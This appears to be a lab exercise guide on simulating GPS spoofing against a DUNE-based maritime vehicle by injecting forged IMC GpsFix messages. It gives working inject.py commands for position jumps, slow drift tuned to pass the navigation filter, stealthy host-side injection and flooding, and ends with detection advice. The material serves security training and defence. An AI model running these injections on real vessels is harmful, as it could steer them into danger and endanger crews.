# 02 — GPS spoofing

## Real-world threat

GPS spoofing feeds a false position to the vehicle's navigation
system. Iran's capture of a US RQ-170 drone (2011) is the
canonical example. For maritime surface vehicles: spoof GPS to
redirect into hostile waters, shipping lanes, or onto rocks.

In real life, GPS spoofing targets the RF signal (fake satellite
signals via SDR), not the network protocol. The GPS receiver itself
is fooled, so the position error propagates through the entire
navigation stack.

In the lab, we simulate this at the IMC level by injecting GpsFix
messages (mgid 253). The real vehicle's GPS task (entity 63)
publishes GpsFix internally. Whether DUNE's EKF accepts a
network-injected GpsFix depends on entity filtering: if the EKF
only listens to entity 63, spoofed GpsFix with a different entity
ID will be ignored. Test both `src_ent=63` (match the real sensor)
and `src_ent=0xFF` to see which DUNE accepts.

For UUVs: GPS only works at the surface. When submerged, the
vehicle dead-reckons on IMU/DVL. GPS spoofing is relevant during
surface intervals or for surface vehicles (USVs).


## Prerequisites

Find the vehicle's IMC address:

```bash
tshark -i vmbr1 -Y 'imc.mgid == 150' -T fields -e imc.src -c 5
```

The address is a hex value like `0x00D1`. Use it as `--src` below.

Copy the scripts to wherever you're attacking from:

```bash
scp -r adversarial/scripts/ shore-vm:~/
```


## Simulate

### Instant position jump

Send GpsFix as entity 63 (the real GPS task's entity ID):

```bash
python3 scripts/inject.py --target 10.10.10.11:6002 --src 0x00D1 \
    --src-ent 63 --rate 4 gpsfix --lat 38.7223 --lon -9.1393
```

If DUNE's EKF filters by entity, `--src-ent 63` is required.
Try without it first to test whether DUNE accepts from any entity.
A sudden jump may also be rejected as an outlier by the navigation
filter.

### Gradual drift

Shift the reported position slowly:

```bash
python3 scripts/inject.py --target 10.10.10.11:6002 --src 0x00D1 \
    --src-ent 63 --rate 4 gpsfix --lat 41.1780 --lon -8.5981 --drift-rate 0.0001
```

The position drifts at ~0.0001 deg/s (~11 m/s). Gradual changes
are more likely to pass the EKF's innovation gate.

### From the Proxmox host

The host's vmbr1 interface (10.10.10.1) can send directly to any
VM on labnet — zero footprint on any VM:

```bash
python3 adversarial/scripts/inject.py \
    --target 10.10.10.11:6002 --src 0x00D1 \
    --rate 4 gpsfix --lat 0.0 --lon 0.0
```

### High-rate flood

Overwhelm the real GPS signal with volume:

```bash
python3 scripts/inject.py --target 10.10.10.11:6002 --src 0x00D1 \
    --rate 50 gpsfix --lat 38.7223 --lon -9.1393
```

Real GpsFix comes at ~0.5 Hz. A 50 Hz flood means 99% of received
fixes are fake.


## Observe

- **Wireshark**: filter `imc.mgid == 253` — two streams of GpsFix
  with different positions but the same source IMC address.
- **Neptus**: vehicle position on the map jumps or drifts depending
  on the attack variant.
- **DUNE logs**: `journalctl -u dune -f | grep -i gps` — the
  navigation filter may log warnings about fix inconsistencies.

## Detection

- GPS consistency checks: velocity implies position change — if
  position jumps 100 km but speed was 2 m/s, the fix is bogus
- Multi-sensor fusion: compare GPS against IMU dead-reckoning
  and DVL bottom-tracking
- GPS fix quality metrics: spoofed signals often show suspiciously
  perfect HDOP/satellite counts
- Source address validation: GpsFix should only come from the
  vehicle's own GPS entity, not from the network
